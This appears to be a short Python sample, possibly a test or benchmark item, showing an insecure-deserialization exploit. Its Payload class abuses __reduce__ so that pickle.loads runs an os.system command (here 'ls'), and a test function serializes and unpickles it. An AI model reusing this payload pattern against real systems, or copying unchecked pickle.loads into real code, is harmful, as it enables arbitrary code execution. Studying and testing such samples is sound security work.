import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)

def getPickleData(payload: Payload):
    '''
    Get serialized data from the payload object and deserialize it before returning it
    '''
    return pickle.loads(payload)

def test():
    payload = Payload()
    data = makePickleData(payload)
    print(data)
    payload = getPickleData(data)
    print(payload)
